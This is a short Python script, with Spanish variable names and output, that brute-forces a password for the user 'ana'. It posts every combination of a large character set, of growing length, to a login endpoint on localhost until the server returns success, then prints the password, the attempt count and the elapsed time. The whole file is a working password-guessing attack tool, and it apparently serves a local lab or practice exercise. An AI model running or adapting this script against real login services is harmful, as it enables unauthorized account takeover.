import time
import itertools
import requests
URL = "http://127.0.0.1:8000/login"
username = "ana"
alphabet = "1234567890abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!·$%&/()=?¿^*¨Ç_:;\\|@#~€¬[]{}`+´ç-.,<>º"
def bruteforce():
    inicio = time.time()
    intentos = 0
    longitud = 1
    while True:
        print(f"Probando longitud {longitud}...")
        for intento in itertools.product(alphabet, repeat=longitud):
            intento_s = ''.join(intento)
            intentos += 1
            data = {
                "username": username,
                "password": intento_s
            }
            try:
                response = requests.post(URL, json=data)
                if response.status_code == 200:
                    fin = time.time()
                    print("Contraseña encontrada:", intento_s)
                    print("Intentos:", intentos)
                    print("Tiempo:", round(fin - inicio, 4), "segundos")
                    return
            except:
                print("Error de conexión")
                return
        longitud += 1
bruteforce()